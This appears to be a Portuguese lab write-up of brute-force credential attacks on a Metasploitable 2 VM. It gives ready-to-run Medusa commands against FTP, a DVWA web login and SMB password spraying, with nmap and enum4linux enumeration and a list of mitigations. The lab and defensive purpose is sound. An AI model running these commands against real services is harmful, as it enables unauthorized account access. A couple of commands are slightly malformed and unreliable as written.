## 1. Objetivo do Projeto 
- Compreender ataques de força bruta em serviços FTP, Web (dvwa) e SMB.
- Utilizar o Medusa para auditoria de credenciais.
- Documentar o processo técnico em detalhes.
- Criar wordlists simples.
- Executar técnicas como password spraying e enumeração SMB.
- Registrar recomendações de segurança.

## 2. Ambiente utilizado
 Sistema -> kali linux, Função -> máquina atacante, Rede -> Host only.
 Sistema -> Metasploitable 2, Função -> máquina vulnerável, Rede -> Host only.

Ferramentas:
- Kali Linux
- Medusa
- Enum4linux-ng
- Smbclient
- DVWA (rodando dentro da metasploitable)
- Wordlist personalizadas
- VirtualBox

## 3. Configuração da rede
   Ambas as máquinas foram configuradas em:
   Virtualbox -> configurações -> Rede -> Host Only

## 4. Wordlists utilizadas

   Users.txt
   - root
   - msfadmin
   - user
   - admin
   - test

   pass.txt
   - 123456
   - password
   - qwerty
   - msfadmin
   - admin
  
## 5. Identificar IP da máquina vulnerável
      No metasploitable, digite: ip a, para acessar ao ip. Está descrito em inet como: 192.168.56.102

## 6. Pingando o ip na ferramenta
   No terminal do kali, digite: ping -c 3

   O foco será o serviço FTP, e o cenário simulado é de um servidor FTP antigo que pode estar com falhas de segurança. O objetivo será verificar se ele está vulnerável ou não.

## 7. Enumeração
   Descobrir quais serviços estão disponíveis utilizando o nmap.
   No kali, digite: nmap -sV -p 21,22,80,445,139 192.168.56.102
   I. -sV -> descobre qual serviço está rodando em cada porta e qual versão.
   II. -p 21,22,80,445,139 -> especifica as portas que você quer testar, evitando scan de todas as portas.
   III. As portas escolhidas são clássicas do metasploitable:
     21 -> FTP
     22 -> SSH
     80 -> HTTP
     445 -> SMB
     139 -> NetBIOS Session Service

   Para confirmar que o serviço FTP está realmente ativo, digite: ftp 192.168.56.102

## 8. Criando nome de usuário e senhas comuns em diferentes arquivos
   echo -e "user\nmsfadmin\nadmin\nroot" > users.txt -> esse comando serve para criar uma wordlist de usuários. Ele cria um arquivo chamado users.txt com estes nomes, um por linha:
   user
   msfadmin
   admin
   root

   e para senhas:
   echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt

## 9. Ataque 1 - Força bruta em FTP
    Depois de verificar se o FTP está ativo, digite: medusa -h 192.168.56.102 -U users.txt -P pass.txt -M ftp -t 6
     -h 192.168.56.102 -> Define o host alvo
     -U users.txt -> Define a wordlist de usuários
     -P pass.txt -> Define a wordlist de senhas
     -M ftp -> Define o módulo (o serviço que será atacado)
     -t 6 -> Define o número de threads
             Mais threads = Ataque mais rápido, mas mais chances do serviço travar.

   Feito isso, adquirimos sucesso na ferramenta. Achamos o user: msfadmin e password: msfadmin
   Conecte em: ftp 192.168.56.102

## 10. Ataque 2 - Força bruta em formulário web (DVWA)
    Acesse no navegador: 192.168.56.102/dvwa/login.php

  Use F12 para abrir a barra de desenvolvedor e identificar detalhes de login, vá em network, clique na primeira aquisição e clique em request.
  Preste atenção em "login failed", o medusa utilizará essa informação como indicador de falhas.

  Criação de wordlist:
  echo -e "user\nmsfadmin\nadmin\nroot" > users.txt -> wordlist de usuários
  echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt -> wordlist de senhas

  Feito isso, vamos utilizar o medusa para simular combinações entre usuários e senhas.
    Digite: medusa -h 192.168.56.102 -U users.txt -P pass.txt -M http \ -m PAGE: '/dvwa/login.php' \ -m 'FAIL=Login failed' -t 6
              medusa -> ferramenta
              -h 192.168.56.102 -> Alvo
              -U users.txt -> wordlist de usuários
              -P pass.txt -> wordlist de senhas
              -M http -> módulo usado (http web login)
              As duas opções -m são parâmetros adicionais do módulo http:
                -m PAGE '/dvwa/login.php' -> diz ao medusa qual é a página de login real que deve ser atacada
                -m 'FAIL=Login failed' -> diz ao medusa que texto identifica uma tentativa fracassada. Se a resposta da página não tiver isso, ele considera login válido
              -t 6 -> número de threads

## 11. Ataque 3 - Enumeração SMB + password spraying
    Digite o comando: enum4linux -a 192.168.56.102 | tee enum4_output.txt
    enum4linux -> Ferramenta usada para enumerar informações SMB de máquinas Windows ou vulneráveis (como a Metasploitable 2).
    -a -> Significa all (modo completo). Executa todas as enumerações possíveis:
    192.168.56.102 -> ip do alvo
    | tee enum4_output.txt -> serve para:
                                  Mostrar a saída na tela
                                  Salvar a mesma saída no arquivo: enum4_output.txt

    Para realizar a leitura do arquivo, digite: less enum4_output.txt

    Criando novas wordlists:
      echo -e "user\nmsfadmin\nservice" > smb_users.txt -> wordlist de usuário
      echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt -> wordlist de senha

    Realizando ataque de password spraying em SMB no alvo 192.168.56.102
    medusa -h 192.168.56.102 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
      -U smb_users.txt -> arquivo com lista de usuário SMB
      -P senhas_spray.txt -> arquivos com senhas curtas usado em password spraying
      -M smbnt -> seleciona o módulo smb em modo NTLM
            Esse é o módulo adequado para autenticação em serviços SMB nos alvos mais antigos (como a Metasploitable).
      -t 2 -> Define número de threads por alvo (concorrência por host).
                                  2 é baixo e reduz risco de travar SMB.
      -T 50 -> Define o timeout da conexão em segundos.

    e por fim, você conectará no servidor SMB do IP 192.168.56.102, usando o usuário msfadmin e a senha msfadmin
    Se autenticar, lista os compartilhamentos SMB disponíveis.
    Se estiver tudo certo, funcionará.

## 12. Medidas de mitigação
    - Utilizar senhas seguras e complexas;
    - Implementar bloqueio de conta após tentativas falhas;
    - Desabilitar serviços desnecessários (FTP anônimo, SMBv1);
    - Usar fail2ban ou mecanismos de rate-limit;
    - Habilitar 2FA;
    - Atualizar servidores e aplicações;
    - Usar CAPTCHA em formulários web;
    - Restringir exposição de serviços internos.
   
## 13. Conclusão
    Este projeto demonstrou na prática como técnicas de força bruta funcionam, como detectar credenciais fracas e a importância do controle de segurança.
      O uso do Medusa, aliado aos ambientes vulneráveis, permitiu simular ataques reais de forma segura e controlada.

      

      

   

  
